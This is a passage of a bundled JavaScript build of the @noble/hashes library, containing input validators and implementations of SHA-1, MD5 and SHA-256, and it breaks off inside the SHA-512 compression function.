(() => {
  // node_modules/@noble/hashes/_u64.js
  var fromNumH = (n) => n / 2 ** 32 | 0;
  var fromNumL = (n) => n >>> 0;
  function setU64FromNum(view, byteOffset, n, isLE) {
    const h2 = fromNumH(n);
    const l = fromNumL(n);
    view.setUint32(byteOffset, isLE ? l : h2, isLE);
    view.setUint32(byteOffset + 4, isLE ? h2 : l, isLE);
  }

  // node_modules/@noble/hashes/utils.js
  function isBytes(a) {
    return a instanceof Uint8Array || ArrayBuffer.isView(a) && a.constructor.name === "Uint8Array" && "BYTES_PER_ELEMENT" in a && a.BYTES_PER_ELEMENT === 1;
  }
  var atitle = (title) => title ? `"${title}" ` : "";
  function anumber(n, title = "") {
    if (typeof n !== "number")
      throw new TypeError(atitle(title) + "expected number, got " + typeof n);
    if (!Number.isSafeInteger(n) || n < 0)
      throw new RangeError(atitle(title) + "expected integer >= 0, got " + n);
    return n;
  }
  function abool(value, title = "") {
    if (typeof value !== "boolean")
      throw new TypeError(atitle(title) + "expected boolean, got type=" + typeof value);
    return value;
  }
  function abytes(value, length, title = "") {
    if (isBytes(value) && (length === void 0 || value.length === length))
      return value;
    if (length !== void 0)
      anumber(length, "length");
    const bytes = isBytes(value);
    const ofLen = length !== void 0 ? ` of length ${length}` : "";
    const got = bytes ? `length=${value.length}` : `type=${typeof value}`;
    const message = atitle(title) + "expected Uint8Array" + ofLen + ", got " + got;
    if (!bytes)
      throw new TypeError(message);
    throw new RangeError(message);
  }
  function aexists(instance, checkFinished = true) {
    if (checkFinished !== true && checkFinished !== false)
      throw new TypeError('"checkFinished" expected boolean, got type=' + typeof checkFinished);
    if (instance.destroyed)
      throw new Error("hash was destroyed");
    if (checkFinished && instance.finished)
      throw new Error("digest() was already called");
  }
  function aoutput(out, instance) {
    abytes(out, void 0, "output");
    const min = instance.outputLen;
    if (!(out.length >= min)) {
      throw new RangeError('"output" expected length >= ' + min);
    }
  }
  function clean(...arrays) {
    for (let i = 0; i < arrays.length; i++) {
      arrays[i].fill(0);
    }
  }
  function createView(arr) {
    return new DataView(arr.buffer, arr.byteOffset, arr.byteLength);
  }
  var hasHexBuiltin = /* @__PURE__ */ (() => (
    // @ts-ignore
    typeof Uint8Array.from([]).toHex === "function" && typeof Uint8Array.fromHex === "function"
  ))();
  var hexes = /* @__PURE__ */ Array.from({ length: 256 }, (_, i) => i.toString(16).padStart(2, "0"));
  function bytesToHex(bytes) {
    abytes(bytes);
    if (hasHexBuiltin)
      return bytes.toHex();
    const batch = [];
    let hex = "";
    for (const byte of bytes) {
      batch.push(hexes[byte]);
      if (batch.length === 4096) {
        hex += batch.join("");
        batch.length = 0;
      }
    }
    return hex + batch.join("");
  }
  function _wrapShortHash(stateful, maxLen, direct, onlyDefaultOpts = false) {
    const U8_PROTOTYPE = Uint8Array.prototype;
    const GET_PROTOTYPE = Object.getPrototypeOf;
    const IS_VIEW = ArrayBuffer.isView;
    const HAS_OWN = Object.prototype.hasOwnProperty;
    const GET_TAG = Object.getOwnPropertyDescriptor(GET_PROTOTYPE(U8_PROTOTYPE), Symbol.toStringTag).get;
    const oneShot = (msg, opts2) => (
      // These intrinsic checks cannot invoke input-controlled code: Proxies fail isView before
      // getPrototypeOf, while subclasses, Buffer, cross-realm views, and forged metadata stay on the
      // stateful path. Passing all checks guarantees a plain Uint8Array, so abytes(msg) is skipped.
      onlyDefaultOpts && opts2 !== void 0 || !IS_VIEW(msg) || GET_PROTOTYPE(msg) !== U8_PROTOTYPE || GET_TAG.call(msg) !== "Uint8Array" || HAS_OWN.call(msg, "length") || HAS_OWN.call(msg, "buffer") || HAS_OWN.call(msg, "byteOffset") || HAS_OWN.call(msg, "byteLength") || msg.length > maxLen ? stateful(msg, opts2) : direct(msg, msg.length)
    );
    return Object.freeze(Object.assign(oneShot, stateful));
  }
  function _initHasher(hashC, hashCons, info) {
    const tmp = hashCons(void 0);
    hashC.outputLen = tmp.outputLen;
    hashC.blockLen = tmp.blockLen;
    hashC.canXOF = tmp.canXOF;
    hashC.create = (opts2) => hashCons(opts2);
    if (info)
      Object.assign(hashC, info);
    return Object.freeze(hashC);
  }
  function _createHasher(hashCons, info) {
    const hashC = (msg, opts2) => {
      const h2 = hashCons(opts2);
      try {
        return h2.update(msg).digest();
      } catch (error) {
        h2.destroy();
        throw error;
      }
    };
    return _initHasher(hashC, hashCons, info);
  }
  var oidNist = (suffix) => ({
    // Current NIST hashAlgs suffixes used here fit in one DER subidentifier octet.
    // Larger suffix values would need base-128 OID encoding and a different length byte.
    oid: Uint8Array.from([6, 9, 96, 134, 72, 1, 101, 3, 4, 2, suffix])
  });

  // node_modules/@noble/hashes/_md.js
  var HashMD = class {
    blockLen;
    outputLen;
    canXOF = false;
    padOffset;
    isLE;
    // For partial updates less than block size
    buffer;
    view;
    finished = false;
    length = 0;
    pos = 0;
    destroyed = false;
    constructor(blockLen, outputLen, padOffset, isLE) {
      anumber(blockLen, "blockLen");
      anumber(outputLen, "outputLen");
      anumber(padOffset, "padOffset");
      abool(isLE, "isLE");
      this.blockLen = blockLen;
      this.outputLen = outputLen;
      this.padOffset = padOffset;
      this.isLE = isLE;
      this.buffer = new Uint8Array(blockLen);
      this.view = createView(this.buffer);
    }
    update(data) {
      aexists(this);
      abytes(data);
      const { view, buffer, blockLen } = this;
      const len = data.length;
      let processed = false;
      for (let pos = 0; pos < len; ) {
        const take = Math.min(blockLen - this.pos, len - pos);
        if (take === blockLen) {
          if (len - pos < 2 * blockLen && data.byteLength - pos >= blockLen) {
            buffer.set(len === blockLen ? data : data.subarray(pos, pos + blockLen));
            this.process(view, 0);
            buffer.fill(0);
            pos += blockLen;
            processed = true;
            continue;
          }
          const dataView = createView(data);
          for (; blockLen <= len - pos; pos += blockLen)
            this.process(dataView, pos);
          processed = true;
          continue;
        }
        buffer.set(pos === 0 && take === len ? data : data.subarray(pos, pos + take), this.pos);
        this.pos += take;
        pos += take;
        if (this.pos === blockLen) {
          this.process(view, 0);
          this.pos = 0;
          processed = true;
        }
      }
      this.length += data.length;
      if (processed)
        this.roundClean();
      return this;
    }
    digestInto(out) {
      aexists(this);
      aoutput(out, this);
      this.finished = true;
      const { buffer, view, blockLen, isLE } = this;
      let { pos } = this;
      buffer[pos++] = 128;
      buffer.fill(0, pos);
      if (this.padOffset > blockLen - pos) {
        this.process(view, 0);
        buffer.fill(0);
      }
      setU64FromNum(view, blockLen - 8, this.length * 8, isLE);
      this.process(view, 0);
      this.roundClean();
      const len = this.outputLen;
      const outLen = len / 4;
      const state = this.get();
      if (len % 4 || outLen > state.length)
        throw new Error("invalid outputLen");
      for (let i = 0, p = 0; i < outLen; i++, p += 4) {
        const w = state[i];
        if (isLE) {
          out[p] = w;
          out[p + 1] = w >>> 8;
          out[p + 2] = w >>> 16;
          out[p + 3] = w >>> 24;
        } else {
          out[p] = w >>> 24;
          out[p + 1] = w >>> 16;
          out[p + 2] = w >>> 8;
          out[p + 3] = w;
        }
      }
    }
    digest() {
      const { buffer, outputLen } = this;
      this.digestInto(buffer);
      const res = buffer.slice(0, outputLen);
      this.destroy();
      return res;
    }
    _cloneIntoMeta(to) {
      const { buffer, length, finished, destroyed, pos } = this;
      to.destroyed = destroyed;
      to.finished = finished;
      to.length = length;
      to.pos = pos;
      if (pos)
        to.buffer.set(buffer);
      return to;
    }
    clone() {
      return this._cloneInto();
    }
  };
  function _primeRoots(out, fn, check) {
    let h2 = 0;
    for (let p = 2, i = 0; i < out.length; p++) {
      let d = 2;
      while (p % d)
        d++;
      if (d === p) {
        const w = fn(p) % 1 * 2 ** 32 | 0;
        out[i++] = w;
        h2 = (h2 << 5) - h2 + w | 0;
      }
    }
    if (h2 !== check)
      throw new Error("invalid SHA2 constants");
    return out;
  }
  var SHA256_IV = /* @__PURE__ */ _primeRoots(
    /* @__PURE__ */ new Uint32Array(8),
    Math.sqrt,
    -1516613119
  );
  var SHA512_IV = /* @__PURE__ */ Uint32Array.from([
    1779033703,
    4089235720,
    3144134277,
    2227873595,
    1013904242,
    4271175723,
    2773480762,
    1595750129,
    1359893119,
    2917565137,
    2600822924,
    725511199,
    528734635,
    4215389547,
    1541459225,
    327033209
  ]);

  // node_modules/@noble/hashes/legacy.js
  var SHA1_IV = /* @__PURE__ */ Uint32Array.from([
    1732584193,
    4023233417,
    2562383102,
    271733878,
    3285377520
  ]);
  var SHA1_W = /* @__PURE__ */ new Int32Array(/* @__PURE__ */ new ArrayBuffer(64));
  var _SHA1 = class extends HashMD {
    A = SHA1_IV[0] | 0;
    B = SHA1_IV[1] | 0;
    C = SHA1_IV[2] | 0;
    D = SHA1_IV[3] | 0;
    E = SHA1_IV[4] | 0;
    constructor() {
      super(64, 20, 8, false);
    }
    get() {
      const { A, B, C, D, E: E2 } = this;
      return [A, B, C, D, E2];
    }
    set(A, B, C, D, E2) {
      this.A = A | 0;
      this.B = B | 0;
      this.C = C | 0;
      this.D = D | 0;
      this.E = E2 | 0;
    }
    _cloneInto(to) {
      (to ||= new this.constructor()).set(...this.get());
      return this._cloneIntoMeta(to);
    }
    // BEGIN generated SHA-1 compression
    // Generated by test/misc/unrolled-legacy.js from RFC 3174. Do not edit by hand.
    // prettier-ignore
    process(view, offset) {
      for (let i = 0; i < 16; i++, offset += 4)
        SHA1_W[i] = view.getInt32(offset, false);
      let { A, B, C, D, E: E2 } = this;
      let x, W;
      for (let i = 0; i < 15; i += 5) {
        E2 = (((E2 + 1518500249 | 0) + SHA1_W[i] | 0) + (D ^ B & (C ^ D)) | 0) + (A << 5 | A >>> 27) | 0;
        B = B << 30 | B >>> 2;
        D = (((D + 1518500249 | 0) + SHA1_W[i + 1] | 0) + (C ^ A & (B ^ C)) | 0) + (E2 << 5 | E2 >>> 27) | 0;
        A = A << 30 | A >>> 2;
        C = (((C + 1518500249 | 0) + SHA1_W[i + 2] | 0) + (B ^ E2 & (A ^ B)) | 0) + (D << 5 | D >>> 27) | 0;
        E2 = E2 << 30 | E2 >>> 2;
        B = (((B + 1518500249 | 0) + SHA1_W[i + 3] | 0) + (A ^ D & (E2 ^ A)) | 0) + (C << 5 | C >>> 27) | 0;
        D = D << 30 | D >>> 2;
        A = (((A + 1518500249 | 0) + SHA1_W[i + 4] | 0) + (E2 ^ C & (D ^ E2)) | 0) + (B << 5 | B >>> 27) | 0;
        C = C << 30 | C >>> 2;
      }
      E2 = (((E2 + 1518500249 | 0) + SHA1_W[15] | 0) + (D ^ B & (C ^ D)) | 0) + (A << 5 | A >>> 27) | 0;
      B = B << 30 | B >>> 2;
      x = SHA1_W[13] ^ SHA1_W[8] ^ SHA1_W[2] ^ SHA1_W[0];
      W = SHA1_W[0] = x << 1 | x >>> 31;
      D = (((D + 1518500249 | 0) + W | 0) + (C ^ A & (B ^ C)) | 0) + (E2 << 5 | E2 >>> 27) | 0;
      A = A << 30 | A >>> 2;
      x = SHA1_W[14] ^ SHA1_W[9] ^ SHA1_W[3] ^ SHA1_W[1];
      W = SHA1_W[1] = x << 1 | x >>> 31;
      C = (((C + 1518500249 | 0) + W | 0) + (B ^ E2 & (A ^ B)) | 0) + (D << 5 | D >>> 27) | 0;
      E2 = E2 << 30 | E2 >>> 2;
      x = SHA1_W[15] ^ SHA1_W[10] ^ SHA1_W[4] ^ SHA1_W[2];
      W = SHA1_W[2] = x << 1 | x >>> 31;
      B = (((B + 1518500249 | 0) + W | 0) + (A ^ D & (E2 ^ A)) | 0) + (C << 5 | C >>> 27) | 0;
      D = D << 30 | D >>> 2;
      x = SHA1_W[0] ^ SHA1_W[11] ^ SHA1_W[5] ^ SHA1_W[3];
      W = SHA1_W[3] = x << 1 | x >>> 31;
      A = (((A + 1518500249 | 0) + W | 0) + (E2 ^ C & (D ^ E2)) | 0) + (B << 5 | B >>> 27) | 0;
      C = C << 30 | C >>> 2;
      for (let i = 20; i < 40; i += 5) {
        x = SHA1_W[i + 13 & 15] ^ SHA1_W[i + 8 & 15] ^ SHA1_W[i + 2 & 15] ^ SHA1_W[i & 15];
        W = SHA1_W[i & 15] = x << 1 | x >>> 31;
        E2 = (((E2 + 1859775393 | 0) + W | 0) + (B ^ (C ^ D)) | 0) + (A << 5 | A >>> 27) | 0;
        B = B << 30 | B >>> 2;
        x = SHA1_W[i + 14 & 15] ^ SHA1_W[i + 9 & 15] ^ SHA1_W[i + 3 & 15] ^ SHA1_W[i + 1 & 15];
        W = SHA1_W[i + 1 & 15] = x << 1 | x >>> 31;
        D = (((D + 1859775393 | 0) + W | 0) + (A ^ (B ^ C)) | 0) + (E2 << 5 | E2 >>> 27) | 0;
        A = A << 30 | A >>> 2;
        x = SHA1_W[i + 15 & 15] ^ SHA1_W[i + 10 & 15] ^ SHA1_W[i + 4 & 15] ^ SHA1_W[i + 2 & 15];
        W = SHA1_W[i + 2 & 15] = x << 1 | x >>> 31;
        C = (((C + 1859775393 | 0) + W | 0) + (E2 ^ (A ^ B)) | 0) + (D << 5 | D >>> 27) | 0;
        E2 = E2 << 30 | E2 >>> 2;
        x = SHA1_W[i & 15] ^ SHA1_W[i + 11 & 15] ^ SHA1_W[i + 5 & 15] ^ SHA1_W[i + 3 & 15];
        W = SHA1_W[i + 3 & 15] = x << 1 | x >>> 31;
        B = (((B + 1859775393 | 0) + W | 0) + (D ^ (E2 ^ A)) | 0) + (C << 5 | C >>> 27) | 0;
        D = D << 30 | D >>> 2;
        x = SHA1_W[i + 1 & 15] ^ SHA1_W[i + 12 & 15] ^ SHA1_W[i + 6 & 15] ^ SHA1_W[i + 4 & 15];
        W = SHA1_W[i + 4 & 15] = x << 1 | x >>> 31;
        A = (((A + 1859775393 | 0) + W | 0) + (C ^ (D ^ E2)) | 0) + (B << 5 | B >>> 27) | 0;
        C = C << 30 | C >>> 2;
      }
      for (let i = 40; i < 60; i += 5) {
        x = SHA1_W[i + 13 & 15] ^ SHA1_W[i + 8 & 15] ^ SHA1_W[i + 2 & 15] ^ SHA1_W[i & 15];
        W = SHA1_W[i & 15] = x << 1 | x >>> 31;
        E2 = (((E2 + (2400959708 | 0) | 0) + W | 0) + (B & C | D & (B | C)) | 0) + (A << 5 | A >>> 27) | 0;
        B = B << 30 | B >>> 2;
        x = SHA1_W[i + 14 & 15] ^ SHA1_W[i + 9 & 15] ^ SHA1_W[i + 3 & 15] ^ SHA1_W[i + 1 & 15];
        W = SHA1_W[i + 1 & 15] = x << 1 | x >>> 31;
        D = (((D + (2400959708 | 0) | 0) + W | 0) + (A & B | C & (A | B)) | 0) + (E2 << 5 | E2 >>> 27) | 0;
        A = A << 30 | A >>> 2;
        x = SHA1_W[i + 15 & 15] ^ SHA1_W[i + 10 & 15] ^ SHA1_W[i + 4 & 15] ^ SHA1_W[i + 2 & 15];
        W = SHA1_W[i + 2 & 15] = x << 1 | x >>> 31;
        C = (((C + (2400959708 | 0) | 0) + W | 0) + (E2 & A | B & (E2 | A)) | 0) + (D << 5 | D >>> 27) | 0;
        E2 = E2 << 30 | E2 >>> 2;
        x = SHA1_W[i & 15] ^ SHA1_W[i + 11 & 15] ^ SHA1_W[i + 5 & 15] ^ SHA1_W[i + 3 & 15];
        W = SHA1_W[i + 3 & 15] = x << 1 | x >>> 31;
        B = (((B + (2400959708 | 0) | 0) + W | 0) + (D & E2 | A & (D | E2)) | 0) + (C << 5 | C >>> 27) | 0;
        D = D << 30 | D >>> 2;
        x = SHA1_W[i + 1 & 15] ^ SHA1_W[i + 12 & 15] ^ SHA1_W[i + 6 & 15] ^ SHA1_W[i + 4 & 15];
        W = SHA1_W[i + 4 & 15] = x << 1 | x >>> 31;
        A = (((A + (2400959708 | 0) | 0) + W | 0) + (C & D | E2 & (C | D)) | 0) + (B << 5 | B >>> 27) | 0;
        C = C << 30 | C >>> 2;
      }
      for (let i = 60; i < 80; i += 5) {
        x = SHA1_W[i + 13 & 15] ^ SHA1_W[i + 8 & 15] ^ SHA1_W[i + 2 & 15] ^ SHA1_W[i & 15];
        W = SHA1_W[i & 15] = x << 1 | x >>> 31;
        E2 = (((E2 + (3395469782 | 0) | 0) + W | 0) + (B ^ (C ^ D)) | 0) + (A << 5 | A >>> 27) | 0;
        B = B << 30 | B >>> 2;
        x = SHA1_W[i + 14 & 15] ^ SHA1_W[i + 9 & 15] ^ SHA1_W[i + 3 & 15] ^ SHA1_W[i + 1 & 15];
        W = SHA1_W[i + 1 & 15] = x << 1 | x >>> 31;
        D = (((D + (3395469782 | 0) | 0) + W | 0) + (A ^ (B ^ C)) | 0) + (E2 << 5 | E2 >>> 27) | 0;
        A = A << 30 | A >>> 2;
        x = SHA1_W[i + 15 & 15] ^ SHA1_W[i + 10 & 15] ^ SHA1_W[i + 4 & 15] ^ SHA1_W[i + 2 & 15];
        W = SHA1_W[i + 2 & 15] = x << 1 | x >>> 31;
        C = (((C + (3395469782 | 0) | 0) + W | 0) + (E2 ^ (A ^ B)) | 0) + (D << 5 | D >>> 27) | 0;
        E2 = E2 << 30 | E2 >>> 2;
        x = SHA1_W[i & 15] ^ SHA1_W[i + 11 & 15] ^ SHA1_W[i + 5 & 15] ^ SHA1_W[i + 3 & 15];
        W = SHA1_W[i + 3 & 15] = x << 1 | x >>> 31;
        B = (((B + (3395469782 | 0) | 0) + W | 0) + (D ^ (E2 ^ A)) | 0) + (C << 5 | C >>> 27) | 0;
        D = D << 30 | D >>> 2;
        x = SHA1_W[i + 1 & 15] ^ SHA1_W[i + 12 & 15] ^ SHA1_W[i + 6 & 15] ^ SHA1_W[i + 4 & 15];
        W = SHA1_W[i + 4 & 15] = x << 1 | x >>> 31;
        A = (((A + (3395469782 | 0) | 0) + W | 0) + (C ^ (D ^ E2)) | 0) + (B << 5 | B >>> 27) | 0;
        C = C << 30 | C >>> 2;
      }
      this.set(A + this.A | 0, B + this.B | 0, C + this.C | 0, D + this.D | 0, E2 + this.E | 0);
    }
    // END generated SHA-1 compression
    roundClean() {
      for (let i = 0; i < 16; i++)
        SHA1_W[i] = 0;
    }
    destroy() {
      this.destroyed = true;
      this.set(0, 0, 0, 0, 0);
      this.buffer.fill(0);
    }
  };
  var sha1 = /* @__PURE__ */ _createHasher(() => new _SHA1());
  var K = /* @__PURE__ */ new Int32Array([
    3614090360,
    3905402710,
    606105819,
    3250441966,
    4118548399,
    1200080426,
    2821735955,
    4249261313,
    1770035416,
    2336552879,
    4294925233,
    2304563134,
    1804603682,
    4254626195,
    2792965006,
    1236535329,
    4129170786,
    3225465664,
    643717713,
    3921069994,
    3593408605,
    38016083,
    3634488961,
    3889429448,
    568446438,
    3275163606,
    4107603335,
    1163531501,
    2850285829,
    4243563512,
    1735328473,
    2368359562,
    4294588738,
    2272392833,
    1839030562,
    4259657740,
    2763975236,
    1272893353,
    4139469664,
    3200236656,
    681279174,
    3936430074,
    3572445317,
    76029189,
    3654602809,
    3873151461,
    530742520,
    3299628645,
    4096336452,
    1126891415,
    2878612391,
    4237533241,
    1700485571,
    2399980690,
    4293915773,
    2240044497,
    1873313359,
    4264355552,
    2734768916,
    1309151649,
    4149444226,
    3174756917,
    718787259,
    3951481745
  ]);
  var md5F = (a, b, c3, d, x, s2) => {
    const F = (a + x | 0) + (d ^ b & (c3 ^ d)) | 0;
    return b + (F << s2 | F >>> 32 - s2) | 0;
  };
  var md5G = (a, b, c3, d, x, s2) => {
    const F = (a + x | 0) + (b & d ^ c3 & ~d) | 0;
    return b + (F << s2 | F >>> 32 - s2) | 0;
  };
  var md5H = (a, b, c3, d, x, s2) => {
    const F = (a + x | 0) + (b ^ (c3 ^ d)) | 0;
    return b + (F << s2 | F >>> 32 - s2) | 0;
  };
  var md5I = (a, b, c3, d, x, s2) => {
    const F = (a + x | 0) + (c3 ^ (b | ~d)) | 0;
    return b + (F << s2 | F >>> 32 - s2) | 0;
  };
  var MD5_IV = /* @__PURE__ */ SHA1_IV.slice(0, 4);
  var MD5_W = /* @__PURE__ */ new Int32Array(/* @__PURE__ */ new ArrayBuffer(64));
  var _MD5 = class extends HashMD {
    A = MD5_IV[0] | 0;
    B = MD5_IV[1] | 0;
    C = MD5_IV[2] | 0;
    D = MD5_IV[3] | 0;
    constructor() {
      super(64, 16, 8, true);
    }
    get() {
      const { A, B, C, D } = this;
      return [A, B, C, D];
    }
    set(A, B, C, D) {
      this.A = A | 0;
      this.B = B | 0;
      this.C = C | 0;
      this.D = D | 0;
    }
    _cloneInto(to) {
      (to ||= new this.constructor()).set(...this.get());
      return this._cloneIntoMeta(to);
    }
    // BEGIN generated MD5 compression
    // Generated by test/misc/unrolled-legacy.js from RFC 1321. Do not edit by hand.
    // prettier-ignore
    process(view, offset) {
      for (let i = 0; i < 16; i++, offset += 4)
        MD5_W[i] = view.getInt32(offset, true);
      let { A, B, C, D } = this;
      for (let i = 0; i < 16; i += 4) {
        A = md5F(A, B, C, D, K[i] + MD5_W[i] | 0, 7);
        D = md5F(D, A, B, C, K[i + 1] + MD5_W[i + 1] | 0, 12);
        C = md5F(C, D, A, B, K[i + 2] + MD5_W[i + 2] | 0, 17);
        B = md5F(B, C, D, A, K[i + 3] + MD5_W[i + 3] | 0, 22);
      }
      for (let i = 16; i < 32; i += 4) {
        A = md5G(A, B, C, D, K[i] + MD5_W[5 * i + 1 & 15] | 0, 5);
        D = md5G(D, A, B, C, K[i + 1] + MD5_W[5 * (i + 1) + 1 & 15] | 0, 9);
        C = md5G(C, D, A, B, K[i + 2] + MD5_W[5 * (i + 2) + 1 & 15] | 0, 14);
        B = md5G(B, C, D, A, K[i + 3] + MD5_W[5 * (i + 3) + 1 & 15] | 0, 20);
      }
      for (let i = 32; i < 48; i += 4) {
        A = md5H(A, B, C, D, K[i] + MD5_W[3 * i + 5 & 15] | 0, 4);
        D = md5H(D, A, B, C, K[i + 1] + MD5_W[3 * (i + 1) + 5 & 15] | 0, 11);
        C = md5H(C, D, A, B, K[i + 2] + MD5_W[3 * (i + 2) + 5 & 15] | 0, 16);
        B = md5H(B, C, D, A, K[i + 3] + MD5_W[3 * (i + 3) + 5 & 15] | 0, 23);
      }
      for (let i = 48; i < 64; i += 4) {
        A = md5I(A, B, C, D, K[i] + MD5_W[7 * i & 15] | 0, 6);
        D = md5I(D, A, B, C, K[i + 1] + MD5_W[7 * (i + 1) & 15] | 0, 10);
        C = md5I(C, D, A, B, K[i + 2] + MD5_W[7 * (i + 2) & 15] | 0, 15);
        B = md5I(B, C, D, A, K[i + 3] + MD5_W[7 * (i + 3) & 15] | 0, 21);
      }
      this.set(A + this.A | 0, B + this.B | 0, C + this.C | 0, D + this.D | 0);
    }
    // END generated MD5 compression
    roundClean() {
      for (let i = 0; i < 16; i++)
        MD5_W[i] = 0;
    }
    destroy() {
      this.destroyed = true;
      this.set(0, 0, 0, 0);
      this.buffer.fill(0);
    }
  };
  var md5 = /* @__PURE__ */ _createHasher(() => new _MD5());

  // node_modules/@noble/hashes/sha2.js
  var SHA256_K = /* @__PURE__ */ _primeRoots(
    /* @__PURE__ */ new Int32Array(64),
    Math.cbrt,
    -366505483
  );
  var SHA256_W = /* @__PURE__ */ new Int32Array(/* @__PURE__ */ new ArrayBuffer(64));
  var sha256OneShotBusy = false;
  function setBig32(out, pos, word) {
    out[pos] = word >>> 24;
    out[pos + 1] = word >>> 16;
    out[pos + 2] = word >>> 8;
    out[pos + 3] = word;
  }
  var SHA256_S = /* @__PURE__ */ new Int32Array(8);
  function sha256Compress(S, W) {
    let A = S[0], B = S[1], C = S[2], D = S[3], E2 = S[4], F = S[5], G = S[6], H = S[7];
    let T1 = 0, T2 = 0;
    for (let i = 0; i < 64; i += 2) {
      const j = i & 15;
      let w0 = W[j];
      if (i >= 16) {
        const W15 = W[j + 1 & 15], W2 = W[j + 14 & 15];
        w0 = (w0 + ((W15 >>> 7 | W15 << 25) ^ (W15 >>> 18 | W15 << 14) ^ W15 >>> 3) | 0) + (W[j + 9 & 15] + ((W2 >>> 17 | W2 << 15) ^ (W2 >>> 19 | W2 << 13) ^ W2 >>> 10) | 0) | 0;
        W[j] = w0;
      }
      T1 = ((H + SHA256_K[i] | 0) + w0 | 0) + (G ^ E2 & (F ^ G)) | 0;
      T1 = T1 + ((E2 >>> 6 | E2 << 26) ^ (E2 >>> 11 | E2 << 21) ^ (E2 >>> 25 | E2 << 7)) | 0;
      T2 = ((A >>> 2 | A << 30) ^ (A >>> 13 | A << 19) ^ (A >>> 22 | A << 10)) + (A & B ^ C & (A ^ B)) | 0;
      H = G;
      G = F;
      F = E2;
      E2 = D + T1 | 0;
      D = C;
      C = B;
      B = A;
      A = T1 + T2 | 0;
      const j1 = i + 1 & 15;
      let w1 = W[j1];
      if (i >= 16) {
        const W15 = W[j1 + 1 & 15], W2 = W[j1 + 14 & 15];
        w1 = (w1 + ((W15 >>> 7 | W15 << 25) ^ (W15 >>> 18 | W15 << 14) ^ W15 >>> 3) | 0) + (W[j1 + 9 & 15] + ((W2 >>> 17 | W2 << 15) ^ (W2 >>> 19 | W2 << 13) ^ W2 >>> 10) | 0) | 0;
        W[j1] = w1;
      }
      T1 = ((H + SHA256_K[i + 1] | 0) + w1 | 0) + (G ^ E2 & (F ^ G)) | 0;
      T1 = T1 + ((E2 >>> 6 | E2 << 26) ^ (E2 >>> 11 | E2 << 21) ^ (E2 >>> 25 | E2 << 7)) | 0;
      T2 = ((A >>> 2 | A << 30) ^ (A >>> 13 | A << 19) ^ (A >>> 22 | A << 10)) + (A & B ^ C & (A ^ B)) | 0;
      H = G;
      G = F;
      F = E2;
      E2 = D + T1 | 0;
      D = C;
      C = B;
      B = A;
      A = T1 + T2 | 0;
    }
    S[0] = A + S[0] | 0;
    S[1] = B + S[1] | 0;
    S[2] = C + S[2] | 0;
    S[3] = D + S[3] | 0;
    S[4] = E2 + S[4] | 0;
    S[5] = F + S[5] | 0;
    S[6] = G + S[6] | 0;
    S[7] = H + S[7] | 0;
  }
  function sha256OneShotCore(input, len, IV, outputLen, W, S) {
    S.set(IV);
    for (let start = 0; ; start += 64) {
      const blockLen = Math.min(64, Math.max(0, len - start));
      let pos = 0;
      for (; pos + 4 <= blockLen; pos += 4) {
        const offset = start + pos;
        W[pos >>> 2] = input[offset] << 24 | input[offset + 1] << 16 | input[offset + 2] << 8 | input[offset + 3];
      }
      for (let i = pos >>> 2; i < 16; i++)
        W[i] = 0;
      let word = 0;
      let shift = 24;
      for (; pos < blockLen; pos++, shift -= 8)
        word |= input[start + pos] << shift;
      if (len >= start && blockLen < 64)
        W[pos >>> 2] = word | 128 << shift;
      const last = len - start < 56;
      if (last)
        W[15] = len * 8;
      sha256Compress(S, W);
      if (last)
        break;
    }
    const out = new Uint8Array(outputLen);
    for (let pos = 0; pos < outputLen; pos += 4)
      setBig32(out, pos, S[pos >>> 2]);
    return out;
  }
  function sha256HashOneShot(input, len, IV, outputLen) {
    const shared = !sha256OneShotBusy;
    const W = shared ? SHA256_W : new Int32Array(16);
    const S = shared ? SHA256_S : new Int32Array(8);
    if (shared)
      sha256OneShotBusy = true;
    try {
      return sha256OneShotCore(input, len, IV, outputLen, W, S);
    } finally {
      for (let i = 0; i < 16; i++)
        W[i] = 0;
      for (let i = 0; i < 8; i++)
        S[i] = 0;
      if (shared)
        sha256OneShotBusy = false;
    }
  }
  function sha256Wrap(stateful, IV) {
    const outputLen = stateful.outputLen;
    return _wrapShortHash(stateful, 119, (input, len) => sha256HashOneShot(input, len, IV, outputLen));
  }
  var SHA2_32B = class extends HashMD {
    // Chaining value in one Int32Array(8), updated in place by the shared sha256Compress().
    S;
    constructor(outputLen, IV) {
      super(64, outputLen, 8, false);
      const S = new Int32Array(8);
      S.set(IV);
      this.S = S;
    }
    get() {
      return this.S;
    }
    _cloneInto(to) {
      (to ||= new this.constructor()).S.set(this.S);
      return this._cloneIntoMeta(to);
    }
    process(view, offset) {
      for (let i = 0; i < 16; i++, offset += 4)
        SHA256_W[i] = view.getInt32(offset, false);
      sha256Compress(this.S, SHA256_W);
    }
    roundClean() {
      for (let i = 0; i < 16; i++)
        SHA256_W[i] = 0;
    }
    destroy() {
      this.destroyed = true;
      this.buffer.fill(0);
      for (let i = 0; i < 8; i++)
        this.S[i] = 0;
    }
  };
  var _SHA256 = class extends SHA2_32B {
    constructor() {
      super(32, SHA256_IV);
    }
  };
  var SHA512_K = /* @__PURE__ */ (() => {
    const K2 = new Uint32Array(160);
    const big = BigInt;
    const _2n = big(2);
    const _3n = big(3);
    const _2_32n = big(2 ** 32);
    for (let p = 2, i = 0; i < 160; p++) {
      let d = 2;
      while (p % d)
        d++;
      if (d < p)
        continue;
      const n = big(p) << big(192);
      let y = big(Math.ceil(Math.cbrt(p) * 2 ** 40)) << big(24);
      let x;
      do {
        x = y;
        y = (_2n * x + n / (x * x)) / _3n;
      } while (y < x);
      K2[i++] = Number(x / _2_32n);
      K2[i++] = Number(x % _2_32n);
    }
    return K2;
  })();
  var SHA512_W_H = /* @__PURE__ */ new Uint32Array(16);
  var SHA512_W_L = /* @__PURE__ */ new Uint32Array(16);
  var SHA512_S = /* @__PURE__ */ new Int32Array(16);
  var sha512OneShotBusy = false;
  function sha512Compress(S, Wh, Wl) {
    let Ah = S[0] | 0;
    let Al = S[1] | 0;
    let Bh = S[2] | 0;
    let Bl = S[3] | 0;
    let Ch = S[4] | 0;
    let Cl = S[5] | 0;
    let Dh = S[6] | 0;
    let Dl = S[7] | 0;
    let Eh = S[8] | 0;
    let El = S[9] | 0;
    let Fh = S[10] | 0;
    let Fl = S[11] | 0;
    let Gh = S[12] | 0;
    let Gl = S[13] | 0;
    let Hh = S[14] | 0;
    let Hl = S[15] | 0;
    for (let i = 0; i < 80; i++) {
      const j = i & 15;
      if (i >= 16) {
        const xh = Wh[j + 1 & 15];
        const xl = Wl[j + 1 & 15];
        const yh = Wh[j + 14 & 15];
        const yl = Wl[j + 14 & 15];
